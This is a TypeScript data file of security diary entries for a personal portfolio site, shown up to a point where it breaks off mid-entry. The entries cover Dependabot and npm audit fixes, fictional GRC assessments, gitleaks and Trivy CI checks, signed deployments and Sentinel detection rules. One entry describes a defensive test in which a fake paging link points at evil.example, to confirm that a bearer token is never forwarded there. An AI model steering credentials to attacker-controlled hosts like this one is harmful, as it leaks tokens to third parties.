export interface DiaryLab {
  title: string
  notes: string[]
  solution: string
  /** Whether the lab was fully solved. Some blind/OAST labs are blocked behind Burp Pro. */
  status?: 'completed' | 'in-progress' | 'blocked'
  /** Reference screenshots, relative to src/assets, e.g. 'Burp/Lab10.webp' */
  screenshots?: string[]
  /** Path to an accompanying automation script, relative to src/assets, e.g. 'LabScripts/sqli_solver.py' */
  script?: string
}

export interface DiaryEntry {
  id: string
  /** ISO date string, e.g. '2026-07-28'. Used for sorting. */
  date: string
  /** Project this entry belongs to, used for filtering (e.g. 'AppSec Homelab'). */
  category: string
  title: string
  /** What you actually did that day. */
  workedOn: string[]
  /** Intro or reflection before lab breakdown. */
  body: string[]
  /** Per-lab write-ups with solutions. */
  labs?: DiaryLab[]
  /** Before/after (or standalone) code snippets, rendered as labelled code blocks after `body`. */
  codeSnippets?: { label: string; code: string }[]
  /** A file of mine shown as a highlighted card inside `body`, after the paragraph at `afterParagraph` (0-based). */
  featuredFile?: {
    label: string
    summary: string
    url: string
    afterParagraph: number
  }
  tools?: string[]
  tags?: string[]
  /** External references, rendered as a list at the end. */
  links?: { label: string; url: string }[]
  milestone?: boolean
  /** Paths relative to src/assets, e.g. 'Homelab/HomeLab3.webp'. */
  screenshots?: string[]
}

/**
 * Add new posts at the top of this array (newest first).
 * Keep dates as YYYY-MM-DD so sorting stays correct.
 */
export const cyberDiaryEntries: DiaryEntry[] = [
  {
    id: 'portfolio-site-entry-5-security-patch-stuck-behind-a-version-conflict',
    date: '2026-12-28',
    category: 'Portfolio Site',
    title: 'A security patch stuck behind a 3D library',
    workedOn: [
      'Found that every Dependabot PR since 12 November had failed CI, and why',
      'Cleared two critical advisories and the version conflict that was blocking the updates',
    ],
    body: [
      "I asked Claude to review this whole site, and the finding that mattered most wasn't about the design. Every Dependabot PR since 12 November had failed CI, eight in a row. Minor and patch updates share one PR and merge on their own when the checks pass. These never passed, so nothing had been updated in six weeks.",
      "Six of the eight failed on the same line. The PR moved three, the 3D library behind the CTF map, to 0.187, and postprocessing 6.39.5 only accepts versions below that. npm ci stopped there, so lint, tests and the audit never ran. The same PR also carried Vite updates. From 19 November it held 8.3.8, and on 16 December a critical advisory came out for the version I was on, fixed in 8.3.7. The patch was already sitting in a PR that couldn't install.",
      'The other two failures were the audit gate doing its job. Those PRs only touched GitHub Actions, but npm audit found critical advisories in packages already on main. My exposure was small: the Vite one needs a dev server open to the network, the cross-spawn one only affects Windows, and the live site is static files. But main itself never went red, because CI only runs on a PR or a push and there had been no push since 12 November.',
      "Claude made the fix on a branch. npm audit fix cleared the advisories. A postprocessing release from 1 November already accepts three 0.187, but it is a dependency of a dependency and the Dependabot PRs never moved it, so Claude updated it separately. The audit is back to 0, and three 0.187 now installs in a test copy. What I haven't fixed is the silence: if the group gets stuck again, nothing tells me except the PR itself.",
      'Grouping updates means one package that will not install holds back every patch beside it. Automatic patching needs something that notices when it stops, because a failed update PR looks a lot like one that is waiting its turn.',
    ],
    codeSnippets: [
      {
        label: 'Why six of the PRs could not install (CI log)',
        code: 'npm error code ERESOLVE\nnpm error Found: three@0.187.0\nnpm error peer three@">= 0.168.0 < 0.187.0" from postprocessing@6.39.5',
      },
    ],
    tools: ['Dependabot', 'npm audit', 'GitHub Actions', 'Claude Code'],
    tags: [
      'Portfolio Site',
      'supply chain',
      'Dependabot',
      'patch management',
      'CI/CD pipeline',
    ],
    links: [
      {
        label: 'Vite advisory GHSA-p4f5-76q4-ffq7',
        url: 'https://github.com/advisories/GHSA-p4f5-76q4-ffq7',
      },
      {
        label: 'cross-spawn advisory GHSA-ghv9-86vm-4v8m',
        url: 'https://github.com/advisories/GHSA-ghv9-86vm-4v8m',
      },
    ],
  },
  {
    id: 'personal-ops-platform-entry-14-learning-iso-27001-with-a-message-that-admits-the-gaps',
    date: '2026-11-12',
    category: 'Personal Ops Platform',
    title: 'A daily ISO 27001 message that admits what I have not built',
    workedOn: [
      'Daily Telegram message with one ISO 27001 clause or Annex A control, 118 in total',
      'Threat model section G, ADR 15 and a new risk for a service that takes no input',
    ],
    body: [
      'I want to understand ISO 27001 properly, and reading it once does not make it stick. So Claude built a small service, to my brief, that sends one clause or Annex A control to Telegram every morning at 09:30, after the diary message. There are 118 entries in a fixed order: the 25 management system clauses first, then the 93 controls. Each one says what it asks, where it shows up in my own projects, and gives one interview-style question. The entry for a day is worked out from the date, so a missed day is skipped and nothing is stored.',
      'The decision I care about is that a fixed file writes the messages, and a model does not. A model would add a bill and a way for a confident wrong claim to reach me every morning, and I am trying to learn the real thing. The standard is copyrighted, so no entry quotes it. Claude wrote them from memory, without the standard open, so the wording needs checking, and I kept that as an open row in the threat model, not a footnote.',
      'The part that took care was the line about my own stack. Several first drafts claimed controls I could not point to, such as a clearer deploy checklist after I forgot the timer, antivirus on the box, and nothing being open to the internet. I removed or softened each one I could not back with something I had built or checked. What is left names the gaps as often as the matches: no internal policy document, no Statement of Applicability, no impartial internal audit, no backup restore test, no outbound allowlist.',
      'The service takes no input and calls nothing except Telegram, so there was nothing to attack. The threat model section for it has five rows instead of a test batch, and one of them, a wrong entry, is still open. It started on the box without trouble, but I have not yet seen its first message, which is due tomorrow at 09:30.',
      'A message that tells you where you fall short is more useful than one that flatters you, and a control I cannot show is a gap I should be able to name. I would rather hear it from my own tooling every morning than discover it in an interview.',
    ],
    tools: ['Docker Compose', 'Telegram', 'TypeScript', 'Bash'],
    tags: ['ISO 27001', 'GRC', 'threat model', 'risk register'],
  },
  {
    id: 'personal-ops-platform-entry-13-audit-caught-an-advisory-on-a-dependency-i-never-chose',
    date: '2026-10-27',
    category: 'Personal Ops Platform',
    title: 'The weekly audit went red on a dependency I never chose',
    workedOn: [
      'Weekly and per-PR dependency audit failed on a new high advisory in body-parser',
      'Traced it to express inside the MCP server and fixed it with a pnpm override',
    ],
    body: [
      'The audit workflow added in Phase 14 failed on a pull request, and the weekly run on main had been red since the 26th. Four days earlier the same job had failed because the npm registry timed out, so Claude read the log before trusting this one. This time it listed a real finding: a high denial of service advisory in body-parser, in the range from 2.0.0 up to but not including 2.4.0. My lockfile had 2.3.0.',
      'I never chose that package. It comes in through express, which the MCP server uses, so the path in the log was packages/mcp-server, express, body-parser. Nothing in my code changed. The advisory was published after my last green run, which is why main went red with no pull request behind it. Only the scheduled run could have caught it.',
      "Claude's first fix was pnpm update on body-parser. It cleared the high finding, but it also moved unrelated development tooling in the lockfile, so Claude threw it away and put an override in the workspace file that requires body-parser 2.4.0 or later, with a comment saying to remove it once express asks for that itself. The lockfile then changed only body-parser and qs. The audit command now exits 0, and 2 low and 3 moderate findings remain below the gate.",
      'The local tests could not cover this. The database was not running, so the MCP server attack tests were skipped, the same as on main. The pull request is open, and both its audit job and its normal check pass in CI. I have not yet seen the audit go green on main after the merge.',
      "A scan that only runs when code changes would have missed this, because the advisory database changed and my code did not. A schedule is what turns a dependency check from a gate on my own edits into a watch on everyone else's.",
    ],
    screenshots: ['PersonalOps/PO26.webp'],
    tools: ['pnpm', 'GitHub Actions', 'Express', 'Bash'],
    tags: ['dependency scanning', 'supply chain', 'advisory', 'CI/CD'],
  },
  {
    id: 'grc-supplier-entry-03-supplier-claims-vs-records',
    date: '2026-10-26',
    category: 'GRC',
    title: 'Testing what a firm says about its suppliers',
    workedOn: [
      'Supplier risk assessment for a fictional accountancy firm',
      'Testing interview statements against the data room',
    ],
    body: [
      'Level 3 of my GRC practice is a supplier and third-party risk assessment of a fictional accountancy firm, scored against its own Supplier Management Policy. Today I turned the policy into a criteria sheet, one rule per row with the evidence I would need to test it. Then I went through the data room and logged each piece of evidence against the rule it supports, with the file and the exact row or clause I relied on.',
      'The part that taught me most was setting the interview statements next to the records. The Operations Director said every supplier has a signed DPA before data is sent, that the register is checked every quarter, and that all client data stays in the UK. The records showed the latest register review was in February, a payroll supplier had told the firm on 9 March it was moving data entry to India, and the log of replies, approvals and signed transfer risk assessments was empty. Under that notice the change is deemed accepted after 30 days of silence, so doing nothing was itself a decision. The IT Lead said supplier accounts are shut the same day a supplier leaves, but the access export still shows enabled accounts for a supplier whose contract ended in March, with logins after that date. Two statements held up. Incidents were logged the day the firm heard of them, and the shared helpdesk logins matched what I was told.',
      "I also logged five requests for evidence the data room did not contain, and recorded what came back instead of assuming. The TalkLoop reply was only an unsigned DPA sent for countersignature, so it did not count as a DPA on file. The two contract clauses I asked for were weaker than the policy requires: the PayrollPlus clause gives 72 hours to report an incident against the policy's 24, and the CloudVault clause sets no time limit. For access reviews, nothing exists in writing. I marked that as evidence requested, not as a pass, and I recorded the two rules I have not tested yet as untested. I stopped at the evidence for each rule and have not written the findings yet.",
      'An interview answer tells you what someone believes about their process, and only a record can show what the process did. The useful habit is to log each statement, find the record that confirms or contradicts it, and treat a missing record as a result in its own right.',
    ],
    screenshots: [
      'GRC/interview-notes-vs-my-notes.webp',
      'GRC/supplier-notice-no-reply-no-tra.webp',
      'GRC/access-export-scanpro-no-mfa.webp',
      'GRC/payrollplus-clause-72-hours.webp',
      'GRC/payrollplus-incident-row.webp',
    ],
    tools: ['Markdown', 'YAML', 'Python'],
    tags: ['GRC', 'third-party risk', 'ISO 27001', 'evidence testing'],
  },
  {
    id: 'grc-lite-entry-3-checks-that-passed-for-the-wrong-reason',
    date: '2026-10-24',
    category: 'GRC Lite',
    title: 'Checks that passed for the wrong reason',
    workedOn: [
      'Claude built a local study web app for grc-lite',
      'Claude proved each of its defences by breaking it',
    ],
    body: [
      'Claude turned grc-lite into a local web app for working through practice assessments, and the interesting part was the threat model. A server on my own machine still has an attacker, because any web page I visit can send requests to localhost. So it only listens on 127.0.0.1 and refuses any request whose Host header is not localhost, which is what a DNS rebinding request looks like. Every API call needs a random token created at startup, and writes must be JSON, which a cross-site form cannot send. Text from files and notes is drawn as plain text under a strict Content-Security-Policy.',
      'Claude proved each defence by removing it and watching a test fail, and over forty breaks that found three checks that proved nothing. One delete test passed even though its deletes had failed with a 415 that was ignored. A symlink test pointed at an invalid file, so following the link looked the same as refusing it. One break never changed the code at all, because the search pattern did not match the formatted source. Where two layers guarded the same path, removing one failed nothing, so both had to be removed to see the test bite.',
      'The same mistake came back with the CSP. The progress bars were sized with a style attribute, which the policy blocks, so every bar drew at full width. The check had read the numbers, not looked at the page. Claude confirmed in the browser that a style attribute does nothing, moved the sizing into the DOM, and added a test that bans style attributes, innerHTML and similar patterns in the page code, then put each one back to check it fails. My first run on a real level found another one Claude had missed: hiding the file list squashed the main pane, because the check covered the CSS rule and not where the panels ended up.',
      'Some of it is only self-discipline. The lock that stops edits after I submit a level, and the rule that opens the answer key only once a level is graded, are undone by deleting a file. The submission hash proves the file matches what I submitted, not when I did the work. Claude tested the Host check with a fake header, not a real rebinding attack.',
      'A check you have never seen fail is the same as no check, and so is a check of the wrong thing. Break the control on purpose and measure the result you actually care about.',
    ],
    codeSnippets: [
      {
        label: 'Host check',
        code: 'app.add_middleware(TrustedHostMiddleware, allowed_hosts=["127.0.0.1", "localhost"])',
      },
    ],
    tools: ['FastAPI', 'pytest', 'curl', 'GitHub Actions'],
    tags: ['GRC Lite', 'secure coding', 'Content-Security-Policy', 'testing'],
    links: [
      {
        label: 'grc-lite on GitHub',
        url: 'https://github.com/charles-goodsir/grc-lite',
      },
    ],
  },
  {
    id: 'grc-lite-entry-2-keeping-account-names-out-of-git',
    date: '2026-10-22',
    category: 'GRC Lite',
    title: 'Keeping account names out of a public repo',
    workedOn: [
      'Claude added Entra ID evidence collectors to grc-lite',
      'Claude broke each safety control to check a test noticed',
    ],
    body: [
      'Phase 5 of grc-lite added two collectors that read Entra ID data and compare it to a rule: leavers must be disabled within a day of their leave date, and every administrator must have MFA registered. Each run adds an evidence entry to the assessment. The repo is public, so the design question was where the account names go. The evidence entry holds counts only, and the names go to a separate file in a collected folder that contains its own .gitignore with a single star, saved so only I can read it.',
      'Live mode reads Microsoft Graph with a token from my signed-in Azure CLI session. It only sends GET requests, and the token only goes to graph.microsoft.com. The detail that is easy to miss is paging. Graph tells the client where the next page is, so a response could name any host, and a naive client would send the bearer token there. Claude added a check that the link starts with graph.microsoft.com and tested it with a fake response pointing at evil.example. Only the first URL was ever requested. Error messages show the HTTP status and Graph error code and nothing else, and a test using a fake token string checks it never appears in an error.',
      'To prove the controls Claude broke each one on purpose and watched for a red test. It emptied the ignore rule, replaced the host check with if False, changed the file mode from 600 to 644, and made the error message include the request headers. Each change failed the test written for it, and Claude restored the code each time. A separate test runs git status in a temporary repo and confirms the evidence file shows as changed while the collected folder and the names never appear.',
      'Everything ran against fixtures with made-up acme.example addresses and a fake token. I have not run live mode against a real tenant, so the Graph response shapes follow the documentation and are unproven. The leavers check only sees the current state, so it cannot tell whether an account that is disabled now was disabled late. The collector also never edits the criteria file. It prints the result it suggests and leaves the decision to the analyst.',
      'Do not rely on remembering to keep sensitive data out of Git. Make the safe path the default, then break it on purpose to see whether anything notices.',
    ],
    codeSnippets: [
      {
        label: 'Paging link check',
        code: 'if not url.startswith(GRAPH):\n    raise CollectError("Graph paging link points outside graph.microsoft.com; refused")',
      },
    ],
    tools: ['Microsoft Graph', 'Azure CLI', 'pytest', 'Git'],
    tags: ['GRC Lite', 'least privilege', 'secrets handling', 'Entra ID'],
    links: [
      {
        label: 'grc-lite on GitHub',
        url: 'https://github.com/charles-goodsir/grc-lite',
      },
    ],
  },
  {
    id: 'grc-lite-entry-1-secret-scan-scanned-every-branch',
    date: '2026-10-22',
    category: 'GRC Lite',
    title: 'The secret scan that failed the wrong PRs',
    workedOn: [
      'Claude added six required CI checks to grc-lite',
      'Claude proved each check by making it fail',
    ],
    body: [
      'Phase 3 of grc-lite put six required checks on every pull request into main: pytest on Python 3.10, 3.12 and 3.14, ruff, pip-audit, and a gitleaks scan over the git history. Claude pinned the actions to commit SHAs and added a checksum check for the gitleaks binary. Branch protection applies to admins too, so I cannot merge past a red check.',
      'To prove each check, Claude opened a throwaway PR that should fail only that check. A broken golden test failed pytest, an unused import failed ruff, and pinning jinja2==3.1.2 made pip-audit list several advisories. The fourth PR added a made-up AWS-shaped key. Branch protection blocked all four, but the secret scan was also red on the three PRs that had no secret in them.',
      "The cause was Claude's config. The checkout fetched every branch, and gitleaks git scans every ref, so the key on the proof-secret branch failed every other PR. That made the secret proof worthless, because I could not tell whether the scan had caught the key or was failing everywhere. Claude closed the proof PRs, deleted the leaking branch first because the scan would still have seen it, and limited the scan to the history that would merge.",
      'Claude reran it with two PRs open at the same time. The fake-key PR failed only the secret scan and was blocked, and the harmless README change passed all six checks while the key branch still existed. Then Claude closed both without merging.',
      'A check that goes red once has not been proved until you know it went red for the reason you meant, and a test with no clean case next to it cannot tell a working control from one that fails everything.',
    ],
    codeSnippets: [
      {
        label: 'Before',
        code: './gitleaks git --redact --no-banner --verbose .',
      },
      {
        label: 'After',
        code: './gitleaks git --redact --no-banner --verbose --log-opts="HEAD" .',
      },
    ],
    tools: [
      'GitHub Actions',
      'gitleaks',
      'pip-audit',
      'Ruff',
      'pytest',
      'GitHub branch protection',
    ],
    tags: [
      'GRC Lite',
      'secret scanning',
      'branch protection',
      'CI/CD pipeline',
    ],
    links: [
      {
        label: 'grc-lite on GitHub',
        url: 'https://github.com/charles-goodsir/grc-lite',
      },
    ],
    milestone: true,
    screenshots: [
      'GRCLite/fake-key-pr-only-secrets-red.webp',
      'GRCLite/harmless-pr-all-green.webp',
    ],
  },
  {
    id: 'personal-ops-platform-entry-12-signed-images-and-verified-deploy',
    date: '2026-10-22',
    category: 'Personal Ops Platform',
    title:
      'A deploy that checks who built the image, and a timer that was never installed',
    workedOn: [
      'Dependency audit in CI and weekly, proved red on a vulnerable dependency',
      'Dependabot with a 7 day cooldown and ignore rules, after it moved my image to Node 25',
      'Release workflow: build, Trivy scan, push by digest, keyless cosign signature',
      'Scan found 14 fixable findings in my own base image, now none',
      'Nightly updater that verifies the signature, stays up or rolls back, and reports every outcome',
      'Next: wrap-up, or a scanning pipeline over my other repos',
    ],
    body: [
      'The mini PC built its own image from source on every deploy, so nothing checked it and nothing scanned it. Claude added a dependency audit as its own workflow, so a registry outage cannot block a merge, and a weekly run for the case where a quiet repo gets no pull requests. To prove it Claude opened a draft pull request that added a package with a known advisory. The audit failed in 6 seconds while the normal build check passed, and the clean pull request passed both. Dependabot came next, with a 7 day cooldown and no auto-merge, and the first thing it did was move my image from Node 24 to Node 25. That PR merged before an ignore rule for the node image existed, and Node 25 is not long term support. Claude put the pinned Node 24 digest back and added rules for the node image, Node types and the pre-1.0 Ollama image.',
      "A release workflow now builds the image on main, scans it with Trivy, pushes it to GHCR by digest and signs it with cosign, using the workflow's own identity and no stored key. It uses no third party actions: Trivy and cosign are downloaded at pinned versions and checked against pinned checksums, which Claude compared with the publishers' own files. Claude scanned the image already on the box before writing the gate, and it had 14 fixable high or critical findings. Seven were in the copy of npm bundled in the Node image, which nothing of mine runs, and seven were in a Debian package the newest base image had not picked up, one of them critical. The final image now drops npm and upgrades that package, and the scan reports none.",
      "The box pulls, and nothing pushes to it. A script checks the digest of main, verifies the signature against my release workflow on main by digest, pulls the image, and waits for every service to stay up for 60 seconds. If they do not, the previous image goes back and the failed digest is skipped. Claude proved the refusals on the box with an image that has no signature and an image signed by Sigstore's own identity. To prove the rollback it asked for 300 seconds of stability in a 15 second wait, which cannot succeed, so the real signed image had to roll back, and the bot container's image id then matched the previous image. The real update stayed up. Its Telegram message did not arrive, because the connection reset and the code only logged the failed send, so the call now retries.",
      'The nightly timer never got installed, and three days later the watchdog told me the image update had not succeeded. The heartbeat was working: the last success was my manual run, and the alert came 26 hours after it. Claude installed the timer and ran the unit once under systemd as my own user. A signature proves where an image came from but says nothing about whether the code is safe, and a rollback restores the image and leaves the database alone, so a migration has to work with the release before it.',
      'The control I trust most in this phase is the one that caught a missed step. A job that stops running needs a heartbeat that someone watches, because a quiet failure produces no error.',
    ],
    tools: [
      'GitHub Actions',
      'Trivy',
      'cosign',
      'Docker',
      'Dependabot',
      'Bash',
    ],
    tags: ['supply chain', 'image signing', 'rollback', 'dependency scanning'],
  },
  {
    id: 'grc-foundation-entry-02-a-rule-with-an-if-in-it',
    date: '2026-10-22',
    category: 'GRC',
    title: 'Seven of eight gaps found, and the rule that started with an if',
    workedOn: [
      'Read the access control, incident and supplier policies for a fictional 21-person dental practice',
      'Checked each rule against the user list, the incident log, the supplier register and the practice manager interview',
      "Logged the patient record access rule as can't test and asked the client for the access logs",
      'Picked seven findings, rated them, and had them graded against the answer key',
    ],
    body: [
      "I assessed a fictional dental practice on three topics: who has access to what, how it handles incidents, and how it manages suppliers that hold patient data. I turned the rules in the three policies into rows on a criteria sheet, logged the evidence for each, and marked each row as meets, gap or can't test. The non-obvious part was that some rules are conditional. The incident procedure only asks for a decision on reporting to the ICO if patient data may be affected, so you cannot test it by counting entries.",
      'I found 7 of the 8 planted gaps. The one I missed was INC-04, where a receptionist emailed a list of patient names and treatments to the wrong patient and the only action was a phone call asking them to delete it. I had marked that rule as meets because 3 of the 5 incidents had a decision logged. That was the wrong test. I should have asked, for each incident, whether the condition applied and then whether a decision was recorded, which would have shown that INC-03 and INC-04 had none. I also submitted seven findings when I had eight slots, rated two of them too low (the unreviewed incidents and the supplier with no data processing agreement), and wrote that the ICO was notified for three incidents when in each case the decision was that no notification was needed. Five of my findings had no Cause line. That was down to my notes tool, which marked Cause as optional, so it never flagged them as missing.',
      "I spent no slots on the password length, the data protection lead role or backups, because none of them broke a rule written in the practice's own policies, and I kept the overseas login inside the MFA finding instead of giving it a slot of its own. I made Cause a required field in the notes tool, so a finding with no cause now shows as incomplete. Next time I will test a conditional rule one item at a time, use every slot, check any claim in my notes against its source before it goes into a finding, and add a Cause line to every finding. A rule that says if needs the condition tested first, and counting the entries that look right hides the one that is not.",
    ],
    codeSnippets: [
      {
        label:
          'Incident procedure step 3, and the two log rows with no decision',
        code: `3. If patient data may be affected, the Practice Manager decides within 72 hours whether the ICO must be told and whether patients must be notified, and records the decision in the log.

| ID | Date | Summary | Action taken | Closed | Review date and cause | ICO / patient decision recorded |
|---|---|---|---|---|---|---|
| INC-03 | 2026-06-19 | Printer left patient letters in the output tray overnight | Letters collected next morning | 2026-06-19 | None | None |
| INC-04 | 2026-07-23 | Receptionist emailed tomorrow's appointment list (patient names and treatments) to the wrong patient with the same first name | Recipient asked by phone to delete it | 2026-07-24 | None | None |`,
      },
      {
        label: 'user-list.csv: five leavers, all still Enabled',
        code: `user,role,hr_status,account_status,last_signin,mfa_enabled
hyg.hart,Hygienist,Left 2026-04-17,Enabled,2026-04-17,Yes
nurse.lowe,Dental nurse,Left 2026-05-29,Enabled,2026-06-12,Yes
nurse.nolan,Dental nurse,Left 2026-09-12,Enabled,2026-09-12,Yes
rec.rees,Reception,Left 2026-07-31,Enabled,2026-08-04,Yes
fin.vance,Finance,Left 2026-03-06,Enabled,2026-03-09,Yes`,
      },
      {
        label: 'notes tool: Cause added to the required fields',
        code: `// before
const REQUIRED = ["title", "criteria", "condition", "consequence", "action", "owner", "due", "likelihood", "lwhy", "impact", "iwhy"];
// after
const REQUIRED = ["title", "criteria", "condition", "cause", "consequence", "action", "owner", "due", "likelihood", "lwhy", "impact", "iwhy"];`,
      },
    ],
    featuredFile: {
      label: 'Findings register (graded)',
      summary: 'My seven findings with ratings, graded against the answer key.',
      url: '/grc/foundation/findings-register-graded.xlsx',
      afterParagraph: 1,
    },
    tools: ['Microsoft 365', 'UK GDPR', 'JavaScript'],
    tags: [
      'GRC',
      'incident response',
      'supplier management',
      'conditional controls',
      'evidence testing',
    ],
    links: [
      { label: 'Engagement scope', url: '/grc/foundation/scope.md' },
      {
        label: 'Access control policy',
        url: '/grc/foundation/access-control-policy.md',
      },
      {
        label: 'Incident procedure and log',
        url: '/grc/foundation/incident-procedure-and-log.md',
      },
      {
        label: 'Supplier policy and register',
        url: '/grc/foundation/supplier-policy-and-register.md',
      },
      { label: 'User list (export)', url: '/grc/foundation/user-list.csv' },
      {
        label: 'Interview notes: practice manager',
        url: '/grc/foundation/interview-notes-practice-manager.md',
      },
      {
        label: 'Findings register with grading (.xlsx)',
        url: '/grc/foundation/findings-register-graded.xlsx',
      },
    ],
  },
  {
    id: 'grc-beginner-entry-01-a-policy-that-names-someone-who-left',
    date: '2026-10-21',
    category: 'GRC',
    title:
      'Five findings on a small firm, and the policy that named someone who had left',
    workedOn: [
      'Read the access control policy and incident procedure for a fictional 15-person accountancy firm',
      'Checked both against the Microsoft 365 user list, the incident log and the office manager interview',
      'Asked the client for the contractor contract and permissions list, and learned neither existed',
      'Wrote five findings with ratings, then had them graded against the answer key',
    ],
    body: [
      'I reviewed a fictional accountancy firm on two topics: who has access to what, and how it handles incidents. I read the two policies first, then checked each against the user list, the incident log and the interview notes. My five findings were an out-of-date incident procedure, a contractor with no contract, MFA not enforced, leavers still enabled and a wrong-client email that was never assessed. The one that needed a cross-check was the incident contact. The procedure names Priya Shah, and the interview says she has left. I went on to the user list, which shows her k.shah account left on 27 February and is still enabled.',
      "I asked the client for the contractor's contract and permissions. Neither existed, only an email agreement. I was graded a B, about 70%. I had caught four of the five planted gaps. I missed the shared office-admin login as a finding, even though it was in my notes. I found two leavers still signing in but missed a third, l.okoro. I rated MFA Medium when it should have been High, because three of the four accounts without it are the partners. I spent one finding on the contractor, which was not a planted gap, and I aimed the wrong-client email finding at a signed deletion confirmation the procedure never asks for. The procedure asks for a partner decision within 72 hours, and the log shows none.",
      'Next time I will quote the policy line before calling something a gap, and count the rows in the evidence before writing a number. I will pick my findings by what the evidence proves, not by what looks most worrying. A control is only as good as the person it names, so check the policy against the people and accounts that exist.',
    ],
    codeSnippets: [
      {
        label: 'user-list.csv: three leavers, all still Enabled',
        code: `user,role,hr_status,account_status,last_signin,mfa_enabled
g.barros,Accountant,Left 2026-06-30,Enabled,2026-07-14,Yes
k.shah,IT lead,Left 2026-02-27,Enabled,2026-03-02,Yes
l.okoro,Admin,Left 2026-09-11,Enabled,2026-09-11,Yes`,
      },
      {
        label: 'user-list.csv: the four accounts with MFA off',
        code: `user,role,hr_status,account_status,last_signin,mfa_enabled
a.holm,Partner,Active,Enabled,2026-10-16,No
b.mossop,Partner,Active,Enabled,2026-10-15,No
c.tran,Partner,Active,Enabled,2026-10-16,No
office-admin,Shared,n/a,Enabled,2026-10-16,No`,
      },
      {
        label: 'Incident procedure steps 3 and 4, and the INC-03 log row',
        code: `3. If client or personal data may be affected, the IT lead tells a partner. The partners decide within 72 hours whether the incident must be reported to the ICO and whether clients must be told.
4. When the incident is closed, the IT lead records the cause in the log.

| ID | Date | Summary | Action taken | Closed | Cause recorded | Client or ICO assessment |
|---|---|---|---|---|---|---|
| INC-03 | 2026-08-04 | Client tax summary emailed to the wrong client (similar company names) | Recipient asked by email to delete it | 2026-08-05 | No | None recorded |`,
      },
      {
        label:
          'Incident procedure step 1, and the user list row for the IT lead',
        code: `1. Anyone who spots a security problem (suspicious email, lost device, wrong recipient, odd login) tells the IT lead straight away: Priya Shah, ext. 214, priya.shah@haldenmoss.example.

user,role,hr_status,account_status,last_signin,mfa_enabled
k.shah,IT lead,Left 2026-02-27,Enabled,2026-03-02,Yes`,
      },
    ],
    tools: ['Microsoft 365', 'UK GDPR'],
    tags: ['GRC', 'access review', 'incident response', 'leavers'],
    links: [
      { label: 'Engagement scope', url: '/grc/beginner/scope.md' },
      {
        label: 'Access control policy',
        url: '/grc/beginner/access-control-policy.md',
      },
      {
        label: 'Incident procedure and log',
        url: '/grc/beginner/incident-procedure-and-log.md',
      },
      { label: 'User list (export)', url: '/grc/beginner/user-list.csv' },
      {
        label: 'Interview notes: office manager',
        url: '/grc/beginner/interview-notes-office-manager.md',
      },
      { label: 'Grading report', url: '/grc/beginner/grading-report.md' },
    ],
  },
  {
    id: 'secure-expense-claims-entry-34-detection-with-nothing-to-judge',
    date: '2026-10-19',
    category: 'Secure Expense Claims',
    title: 'Two Sentinel detections, and a quiet test that proved nothing',
    milestone: true,
    workedOn: [
      'Copied every audit row to the logs after a successful save, ids only',
      'Turned on Sentinel for the workspace in Terraform',
      "Wrote a rule for an approval by someone who is not the employee's manager, as code",
      'Wrote a second rule for a decision soon after the manager was changed, which fired on real traffic',
      'Tested each query on made-up log lines first, and broke one to see it fail',
    ],
    body: [
      "The audit trail lived only in Postgres, so nothing could watch it. I made the API write one log line per audit row after the save succeeds, with the actor, claim, employee and status change as ids and nothing else. A failed save, like a concurrency conflict, writes no row and no line. I put it in one place, the context's save method, so every writer is covered.",
      "The first rule flags an approval or rejection by someone who is not the employee's manager. The API already refuses that with a 404, so the rule is a second layer that would catch an API bug or a database edit. It works out the manager from the SetManager lines in the same logs, not from the API's own query. I proved the logic on a table of made-up lines first: a legitimate approval stays quiet, an approval after the manager changed alerts, and an employee with no history is ignored. Flipping the comparison made the quiet row appear and the alert row vanish, so the comparison decides the result. Then I deployed it as Terraform and read the stored rule back from Azure.",
      "Two things did not work the first time. My query for the audit lines used startswith and found nothing, because the console log prints each entry over two lines and indents the message, and the tests had passed because they read the message itself. Then I checked the deployed rule against real approvals. No incident appeared, which looked like a pass, but a query showing each decision with its manager said NO MANAGER HISTORY for both. Alice's manager had been set before the logging existed, so the rule had nothing to compare. After Adam set the manager again, the same query said the manager matches.",
      "The second rule flags a decision by a manager assigned less than an hour earlier, the pattern for routing someone's claims to a friend. It went through the same made-up-lines test, and then on the live app it showed an incident when Adam changed Alice's manager and Manny approved her claim. That is a rule firing on real traffic from the real API. I decided not to build a third rule for approvals with no history. It is a known limit, written into the docs, with the production answer of logging the manager at decision time.",
      "That closes Secure Expense Claims. Across the 34 entries the same four mistakes kept turning up. A control looked on and was off: an auto-merge that didn't wait for CI, an assignment setting that did nothing, a scanner that was never enrolled, a rule with no history to compare. A test passed because it never ran the case it was meant to judge. A green plan or a successful apply told me what was asked, not what was true. And a guardrail sat where the thing it guarded could reach it.",
      "Three steps worked each time. Put the rule where the guarded thing can't change it, in the database, in Entra, in Azure Policy or in a role with one data action. Break it on purpose and watch the test fail. Read the live setting back after every apply. I'll treat those as standing steps in the next project.",
    ],
    tools: ['Microsoft Sentinel', 'KQL', 'Log Analytics', 'Terraform', '.NET'],
    tags: [
      'detection engineering',
      'audit logging',
      'false negatives',
      'Sentinel',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC90.webp',
      'SecureExpenseClaims/SEC87.webp',
      'SecureExpenseClaims/SEC88.webp',
      'SecureExpenseClaims/SEC89.webp',
      'SecureExpenseClaims/SEC91.webp',
      'SecureExpenseClaims/SEC92.webp',
      'SecureExpenseClaims/SEC93.webp',
    ],
  },
  {
    id: 'personal-ops-platform-entry-11-pending-charges',
    date: '2026-10-16',
    category: 'Personal Ops Platform',
    title:
      'Pending charges in their own table, and a leak test that proved nothing',
    workedOn: [
      'Found why the briefing said nothing was spent: the bank had not settled the charges',
      'Pending charges in their own table, replaced whole on every sync',
      'Description masked, used only for my rules, and out of reach of the dashboard role',
      'Briefing and dashboard show settled plus pending as an estimate',
      'Alerts and the payday plan stay on settled spending only',
      'Next: dependency scanning and signed images',
    ],
    body: [
      'The 16 October briefing said I had spent nothing the day before, and my bank app showed four pending card charges. The sync had run and added rows, so it was working. Akahu lists a purchase from its main endpoint only after the bank settles it, which can take days. Pending charges come from a separate endpoint that the sync never called. Claude made one read-only call to check that a personal app could use it, printing only the count and the field names, and it returned the four.',
      "Akahu's docs say pending charges have no id and no category, can change, and that the local copy should be rebuilt on every fetch. So Claude put them in their own table, replaced whole inside one transaction on every sync, and matched nothing against the settled transactions. A charge that settles drops out of one table and appears in the other. The client reads four fields and never the meta block, which can hold account numbers, and it caps the response at 1,000 items. The description is stored masked and cut to 300 characters. It exists only so my own rules can keep rent out of the estimate, and the dashboard role has a column grant that leaves it out.",
